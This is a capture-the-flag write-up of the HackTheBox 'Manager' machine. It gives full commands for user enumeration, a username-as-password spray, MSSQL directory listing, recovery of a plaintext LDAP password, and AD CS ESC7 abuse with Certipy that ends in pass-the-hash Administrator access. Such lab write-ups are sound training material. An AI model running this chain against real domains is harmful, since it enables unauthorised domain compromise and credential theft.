---
title: "Manager HackTheBox Writeup: MSSQL Enumeration and AD CS ESC7"
description: >-
  Manager HackTheBox Medium Windows machine writeup covering domain enumeration,
  MSSQL directory discovery, credential recovery, WinRM access, and AD CS ESC7
  abuse.
icon: microsoft
---

# Manager HackTheBox Writeup: MSSQL Enumeration and AD CS ESC7

{% embed url="https://app.hackthebox.com/machines/manager" %}

{% hint style="warning" %}
**Skills:**

* Active Directory enumeration
* MSSQL enumeration and credential recovery
* WinRM access
* Active Directory Certificate Services ESC7
{% endhint %}

## Reconnaissance

Create a workspace and confirm the target is reachable.

{% code overflow="wrap" %}
```bash
export TARGET='10.129.10.194'
export DOMAIN='manager.htb'
export DC="dc01.$DOMAIN"

mkdir -p {nmap,content,scripts,exploit}
ping -c 1 "$TARGET"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2014).png" alt="Ping reply from the target"><figcaption><p>Target connectivity is confirmed.</p></figcaption></figure>

Run a full TCP port scan.

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 "$TARGET" -oG nmap/allPorts
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2017).png" alt="Full TCP port scan"><figcaption><p>Initial port discovery.</p></figcaption></figure>

The host exposes the following ports:

> 53, 80, 88, 135, 139, 389, 445, 464, 593, 636, 1433, 3268, 3269, 5985, 9389, 49667, 49695, 49696, 49697, 49727, 49795, 58654

Run service and version detection against the discovered ports.

{% code overflow="wrap" %}
```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,49667,49695,49696,49697,49727,49795,58654 "$TARGET" -oN nmap/targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2015).png" alt="Nmap service detection"><figcaption><p>Service enumeration identifies the Manager domain.</p></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2016).png" alt="Nmap domain controller services"><figcaption><p>Active Directory, MSSQL, and WinRM are available.</p></figcaption></figure>

Add the domain and domain controller to `/etc/hosts`.

{% code overflow="wrap" %}
```bash
echo "$TARGET $DOMAIN $DC" | sudo tee -a /etc/hosts
```
{% endcode %}

### Domain enumeration

Use anonymous RID cycling to enumerate domain users.

{% code overflow="wrap" %}
```bash
nxc smb "$TARGET" -u guest -p '' --rid-brute 10000

nxc smb "$TARGET" -u guest -p '' --rid-brute 10000 \
  | grep 'SidTypeUser' \
  | cut -d '\\' -f 2 \
  | cut -d ' ' -f 1 > users.txt
```
{% endcode %}

This returns the following users:

> Administrator\
> Guest\
> krbtgt\
> DC01$\
> Zhong\
> Cheng\
> Ryan\
> Raven\
> JinWoo\
> ChinHae\
> Operator

<figure><img src="../../.gitbook/assets/image (2018).png" alt="RID cycling results"><figcaption><p>RID cycling identifies domain accounts.</p></figcaption></figure>

Confirm the usernames with Kerberos.

{% code overflow="wrap" %}
```bash
kerbrute userenum -d "$DOMAIN" --dc "$TARGET" users.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2019).png" alt="Kerberos user enumeration"><figcaption><p>The candidate accounts are valid.</p></figcaption></figure>

Create case variations of the usernames. Then use them as passwords for an SMB spray.

{% code overflow="wrap" %}
```bash
while read -r user; do
  [ -n "$user" ] && eval echo "$(echo "$user" | sed 's/./{\\L&,\\U&}/g')"
done < users.txt | tr ' ' '\n' > passwords.txt

nxc smb "$TARGET" -u users.txt -p passwords.txt --continue-on-success
```
{% endcode %}

The spray identifies valid credentials:

* Username: `operator`
* Password: `operator`

<figure><img src="../../.gitbook/assets/image (2020).png" alt="Valid Operator credentials"><figcaption><p>Operator authenticates successfully over SMB.</p></figcaption></figure>

### MSSQL enumeration

Use Windows authentication to connect to MSSQL as `operator`.

{% code overflow="wrap" %}
```bash
mssqlclient.py "$DOMAIN/operator:operator@$TARGET" -windows-auth
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2021).png" alt="MSSQL connection as Operator"><figcaption><p>The Operator account reaches MSSQL.</p></figcaption></figure>

`operator` cannot enable `xp_cmdshell`. However, `xp_dirtree` can enumerate directories.

{% code overflow="wrap" %}
```sql
-- This requires sysadmin privileges and fails for operator.
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

xp_dirtree 'C:\inetpub\wwwroot'
```
{% endcode %}

The IIS web root contains `website-backup-27-07-23-old.zip`.

{% embed url="https://hackviser.com/tactics/pentesting/services/mssql" %}

<figure><img src="../../.gitbook/assets/image (2022).png" alt="IIS web root directory listing"><figcaption><p>The website backup is visible through MSSQL.</p></figcaption></figure>

Download and extract the archive.

{% code overflow="wrap" %}
```bash
wget "http://$DOMAIN/website-backup-27-07-23-old.zip"
unzip website-backup-27-07-23-old.zip
find . -type f | sort
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2023).png" alt="Extracted website backup"><figcaption><p>The archive includes an old LDAP configuration.</p></figcaption></figure>

The `.old-conf.xml` file stores an LDAP credential.

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<ldap-conf xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <server>
    <host>dc01.manager.htb</host>
    <open-port enabled="true">389</open-port>
    <secure-port enabled="false">0</secure-port>
    <search-base>dc=manager,dc=htb</search-base>
    <server-type>microsoft</server-type>
    <access-user>
      <user>raven@manager.htb</user>
      <password>R4v3nBe5tD3veloP3r!123</password>
    </access-user>
  </server>
</ldap-conf>
```
{% endcode %}

* Username: `raven@manager.htb`
* Password: `R4v3nBe5tD3veloP3r!123`

<figure><img src="../../.gitbook/assets/image (2024).png" alt="Recovered Raven credentials"><figcaption><p>The recovered credentials authenticate successfully.</p></figcaption></figure>

### User access

Validate Raven's access over SMB and WinRM.

{% code overflow="wrap" %}
```bash
nxc smb "$TARGET" -u raven -p 'R4v3nBe5tD3veloP3r!123'
nxc winrm "$TARGET" -u raven -p 'R4v3nBe5tD3veloP3r!123'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2025).png" alt="Raven WinRM access"><figcaption><p>Raven has WinRM access.</p></figcaption></figure>

Connect as Raven and retrieve `user.txt`.

{% code overflow="wrap" %}
```bash
evil-winrm -i "$TARGET" -u raven -p 'R4v3nBe5tD3veloP3r!123'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2026).png" alt="Raven shell and user flag"><figcaption><p>User access is established.</p></figcaption></figure>

Inspect the account's group membership.

{% code overflow="wrap" %}
```powershell
whoami /all
```
{% endcode %}

Raven belongs to **Certificate Service DCOM Access**. This points to Active Directory Certificate Services.

<figure><img src="../../.gitbook/assets/image (2028).png" alt="Raven group membership"><figcaption><p>Raven has certificate-service access.</p></figcaption></figure>

### Active Directory Certificate Services

Synchronize the local clock with the domain controller.

{% code overflow="wrap" %}
```bash
faketime "$(rdate -n 10.129.10.215 -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh
```
{% endcode %}

Use Certipy to find vulnerable certificate services.

{% code overflow="wrap" %}
```bash
certipy find \
  -u 'raven@manager.htb' \
  -p 'R4v3nBe5tD3veloP3r!123' \
  -target-ip "$TARGET" \
  -dc-ip "$TARGET" \
  -vulnerable -stdout
```
{% endcode %}

The certificate authority is `manager-DC01-CA`.

<figure><img src="../../.gitbook/assets/image (2029).png" alt="Certipy certificate authority enumeration"><figcaption><p>Certipy identifies the enterprise certificate authority.</p></figcaption></figure>

The CA is vulnerable to **ESC7**. Raven has CA-management permissions.

<figure><img src="../../.gitbook/assets/image (2030).png" alt="Certipy ESC7 finding"><figcaption><p>ESC7 allows Raven to manage the certificate authority.</p></figcaption></figure>

{% embed url="https://x7331.gitbook.io/boxes/tl-dr/active-directory/attacks/adcs/esc-vectors" %}

List the enabled templates. If `SubCA` is disabled, enable it first.

{% code overflow="wrap" %}
```bash
certipy ca \
  -u 'raven@manager.htb' \
  -p 'R4v3nBe5tD3veloP3r!123' \
  -dc-ip "$TARGET" \
  -target-ip "$TARGET" \
  -ca 'manager-DC01-CA' \
  -enable-template 'SubCA'

certipy ca \
  -u 'raven@manager.htb' \
  -p 'R4v3nBe5tD3veloP3r!123' \
  -dc-ip "$TARGET" \
  -target-ip "$TARGET" \
  -ca 'manager-DC01-CA' \
  -list-templates
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2032).png" alt="SubCA template enabled"><figcaption><p>The SubCA template is enabled.</p></figcaption></figure>

The available templates include `SubCA`, `User`, `Administrator`, and domain-controller templates.

<figure><img src="../../.gitbook/assets/image (2031).png" alt="Certificate template list"><figcaption><p>Template enumeration confirms SubCA availability.</p></figcaption></figure>

Add Raven as a certificate officer.

{% code overflow="wrap" %}
```bash
certipy ca \
  -u 'raven@manager.htb' \
  -p 'R4v3nBe5tD3veloP3r!123' \
  -dc-ip "$TARGET" \
  -target-ip "$TARGET" \
  -ca 'manager-DC01-CA' \
  -add-officer raven
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2035).png" alt="Raven added as certificate officer"><figcaption><p>Raven can now issue pending requests.</p></figcaption></figure>

Request a SubCA certificate for Administrator. The request is initially denied, but Certipy saves the private key and returns a request ID.

{% code overflow="wrap" %}
```bash
certipy req \
  -u 'raven@manager.htb' \
  -p 'R4v3nBe5tD3veloP3r!123' \
  -dc-ip "$TARGET" \
  -target-ip "$TARGET" \
  -ca 'manager-DC01-CA' \
  -template 'SubCA' \
  -upn 'Administrator'
```
{% endcode %}

For this run, the request ID is `19` and the private key is saved as `19.key`.

<figure><img src="../../.gitbook/assets/image (2043).png" alt="Denied SubCA certificate request"><figcaption><p>The failed request provides the request ID and private key.</p></figcaption></figure>

Issue the pending request, then retrieve the certificate. Replace `19` with your own request ID.

{% code overflow="wrap" %}
```bash
certipy ca \
  -u 'raven@manager.htb' \
  -p 'R4v3nBe5tD3veloP3r!123' \
  -dc-ip "$TARGET" \
  -target-ip "$TARGET" \
  -ca 'manager-DC01-CA' \
  -issue-request 19

certipy req \
  -u 'raven@manager.htb' \
  -p 'R4v3nBe5tD3veloP3r!123' \
  -dc-ip "$TARGET" \
  -target-ip "$TARGET" \
  -ca 'manager-DC01-CA' \
  -retrieve 19
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2042).png" alt="Issued certificate request"><figcaption><p>The pending request is issued.</p></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2044).png" alt="Retrieved administrator certificate"><figcaption><p>The Administrator certificate is retrieved.</p></figcaption></figure>

If Kerberos authentication fails because of clock skew, start a shell with the target time.

{% code overflow="wrap" %}
```bash
faketime "$(rdate -n "$TARGET" -p | awk '{print $2, $3, $4}' | date -f - '+%Y-%m-%d %H:%M:%S')" zsh
```
{% endcode %}

Authenticate with the generated certificate to recover the Administrator NTLM hash.

{% code overflow="wrap" %}
```bash
certipy auth -pfx administrator.pfx -domain "$DOMAIN" -dc-ip "$TARGET"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2045).png" alt="Certipy administrator authentication"><figcaption><p>Certipy returns the Administrator NTLM hash.</p></figcaption></figure>

Use the hash for a WinRM session and retrieve `root.txt`.

{% code overflow="wrap" %}
```bash
evil-winrm -i "$TARGET" -u Administrator -H '<administrator-ntlm-hash>'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2046).png" alt="Administrator shell and root flag"><figcaption><p>Administrator access completes the machine.</p></figcaption></figure>
